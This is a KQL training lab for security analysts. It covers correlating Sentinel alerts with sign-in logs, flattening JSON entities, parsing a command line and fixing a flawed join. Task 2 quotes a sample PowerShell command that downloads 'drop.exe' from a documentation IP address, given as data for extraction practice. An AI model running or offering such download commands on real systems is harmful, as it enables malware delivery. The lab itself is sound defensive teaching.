# Day 23 Lab — Correlate Sign-Ins + Alerts, Flatten JSON & Fix Bad Join

> **Lab Navigation:** [🏠 README](../../README.md) · [📘 Day 23 Notes](../day-23-kql-joins-parsing.md) · [← Day 22 Lab](./day-22-lab-kql-core.md) · [Next Lab: Day 24 →](./day-24-lab-sc200-schemas.md)

## Objective
Write a fast **`let` + `join`** correlation query, flatten nested JSON arrays with **`mv-expand`**, parse a command line with **`extract`**, and fix a **broken/slow join**.

---

## Task 1 — Correlate Alerts With Sign-Ins Using `let` + `join`

```kql
let Lookback = 24h;
let AlertedUsers =
    SecurityAlert
    | where TimeGenerated > ago(Lookback)
    | mv-expand Entity = parse_json(Entities)
    | where Entity.Type == "account"
    | extend AccountUPN = tostring(Entity.Name)
    | distinct AccountUPN;
AlertedUsers
| join kind=inner (
    SigninLogs
    | where TimeGenerated > ago(Lookback)
    | project TimeGenerated, UserPrincipalName, IPAddress, AppDisplayName, ResultType
) on $left.AccountUPN == $right.UserPrincipalName
```

*Check:*
1. What does **`mv-expand Entity = parse_json(Entities)`** do if one alert contains 4 entities?
2. Why did we put `AlertedUsers` (small) on the **left** instead of `SigninLogs` (huge)?

---

## Task 2 — Parse an Encoded Command Line (`extract` / `parse`)

Extract the **URL** and **output filename** from this string:
`cmd.exe /c powershell -c "iwr http://203.0.113.10/drop.exe -OutFile C:\Temp\drop.exe"`

```kql
print Cmd = 'cmd.exe /c powershell -c "iwr http://203.0.113.10/drop.exe -OutFile C:\\Temp\\drop.exe"'
| extend Url = extract(@"(https?://\S+)", 1, Cmd)
| extend OutFile = extract(@"-OutFile\s+(\S+)", 1, Cmd)
```

---

## Task 3 — Intentionally Break It! (Bad Join Key + Missing `kind=`)

Spot the **3 bugs** in this broken join:
```kql
SigninLogs
| join (
    SecurityAlert
) on $left.UserPrincipalName == $right.CompromisedEntity
```
*(Hint: 1. Missing time filters & wrong table order! 2. Missing explicit `kind=` — defaults to `innerunique`! 3. Key mismatch: `UserPrincipalName` is `alice@contoso.com`, while `CompromisedEntity` may be a **hostname** or `DOMAIN\alice` — case/format mismatch!)*

```text
Your 3 fixes + improved KQL snippet:


```

## Self-Check Rubric
- [ ] Explicitly specified `kind=inner` / `leftouter` / `leftanti`.
- [ ] Used `parse_json()` + `mv-expand` to flatten JSON arrays cleanly.
- [ ] Explained why **key normalization** (`tolower()`, matching formats) and **small-left + time-filtered** joins matter.
